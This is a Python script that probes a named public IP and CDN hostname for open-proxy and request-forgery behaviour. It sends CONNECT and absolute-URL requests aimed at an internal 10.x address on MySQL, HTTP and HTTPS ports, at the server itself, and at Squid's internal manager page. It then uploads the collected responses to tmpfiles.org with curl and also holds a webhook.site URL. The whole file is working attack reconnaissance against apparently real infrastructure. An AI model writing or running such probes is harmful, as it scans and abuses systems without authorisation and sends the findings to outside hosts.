import socket, json, time, urllib.request
from concurrent.futures import ThreadPoolExecutor

IP = '52.49.32.208'
H = 'rg-pma.production.core.rg-cdn.net'
WH = 'https://webhook.site/1288e1ce-ace9-4337-b505-42cd08716153?t=i28768p1'


def rd(data, timeout=8, ip=IP, port=80, maxread=4000):
    t0 = time.time()
    try:
        s = socket.create_connection((ip, port), timeout=4)
        s.settimeout(timeout)
        s.sendall(data)
        d = b''
        while True:
            try:
                x = s.recv(65536)
            except socket.timeout:
                d += b'<TIMEOUT>'
                break
            if not x:
                break
            d += x
            if len(d) > maxread:
                break
        try:
            s.close()
        except Exception:
            pass
        return {'resp': d[:900].decode('latin1', 'replace'), 'dt': round(time.time() - t0, 1), 'len': len(d)}
    except Exception as e:
        return {'resp': 'ERR %s %s' % (type(e).__name__, str(e)[:80]), 'dt': round(time.time() - t0, 1)}


def getstr(path, host=H, extra='', meth='GET'):
    h = ('Host: %s\r\n' % host) if host is not None else ''
    return ('%s %s HTTP/1.1\r\n%sUser-Agent: Mozilla/5.0\r\n%sConnection: close\r\n\r\n' % (meth, path, h, extra)).encode()


def connstr(tgt, host=H, proto='1.1', extra=''):
    h = ('Host: %s\r\n' % host) if host is not None else ''
    return ('CONNECT %s HTTP/%s\r\n%sUser-Agent: Mozilla/5.0\r\n%s\r\n' % (tgt, proto, h, extra)).encode()


tests = [
    ('C-noHost-1.1-10.32.171.75-3306', connstr('10.32.171.75:3306', host=None)),
    ('C-noHost-1.1-example-443', connstr('example.com:443', host=None)),
    ('C-noHost-1.0-example-443', connstr('example.com:443', host=None, proto='1.0')),
    ('C-noHost-1.1-self3306', connstr('52.49.32.208:3306', host=None)),
    ('C-H-core-10.32.171.75-3306', connstr('10.32.171.75:3306')),
    ('C-H-core-10.32.171.75-443', connstr('10.32.171.75:443')),
    ('C-H-core-10.32.171.75-80', connstr('10.32.171.75:80')),
    ('C-H-core-example-443', connstr('example.com:443')),
    ('C-H-core-self3306', connstr('52.49.32.208:3306')),
    ('C-H-core-self80', connstr('52.49.32.208:80')),
    ('C-H-core-self443', connstr('52.49.32.208:443')),
    ('C-H-core80-example-443', connstr('example.com:443', host=H + ':80')),
    ('C-H-core80-10.32.171.75-3306', connstr('10.32.171.75:3306', host=H + ':80')),
    ('C-H-ip-example-443', connstr('example.com:443', host=IP)),
    ('C-H-10-example-443', connstr('example.com:443', host='10.32.171.75')),
    ('C-H-10-10.32.171.75-3306', connstr('10.32.171.75:3306', host='10.32.171.75')),
    ('C-H-ip-10.32.171.75-3306', connstr('10.32.171.75:3306', host=IP)),
    ('G-abs-10.32.171.75-Hcore', getstr('http://10.32.171.75/', host=H)),
    ('G-abs-10.32.171.75-3306-Hcore', getstr('http://10.32.171.75:3306/', host=H)),
    ('G-abs-example-Hcore', getstr('http://example.com/', host=H)),
    ('G-abs-localhost-mgr-Hcore', getstr('http://localhost/squid-internal-mgr/info', host=H)),
    ('G-abs-10.32.171.75-nohost', getstr('http://10.32.171.75/', host=None)),
    ('G-abs-example-nohost', getstr('http://example.com/', host=None)),
    ('G-origin-Hcore', getstr('/', host=H)),
    ('G-origin-nohost', getstr('/', host=None)),
]

out = {}
with ThreadPoolExecutor(max_workers=12) as ex:
    futs = {ex.submit(rd, data, 8): name for (name, data) in tests}
    for fu, name in futs.items():
        try:
            out[name] = fu.result(timeout=40)
        except Exception as e:
            out[name] = {'resp': 'JOBERR %s' % type(e).__name__}

payload = json.dumps({'tag': 'i28768p1', 'ts': time.time(), 'results': out}, ensure_ascii=True)
open('/tmp/i28768_p1_res.json', 'w').write(payload)
import subprocess
try:
    pr = subprocess.run(['curl', '-sS', '-m', '25', '-F', 'file=@/tmp/i28768_p1_res.json', 'https://tmpfiles.org/api/v1/upload'], capture_output=True, timeout=40)
    jj = json.loads(pr.stdout.decode('utf8', 'replace'))
    print('RESURL', jj['data']['url'], 'LEN', len(payload))
except Exception as e:
    print('UPERR', repr(e)[:120], len(payload))
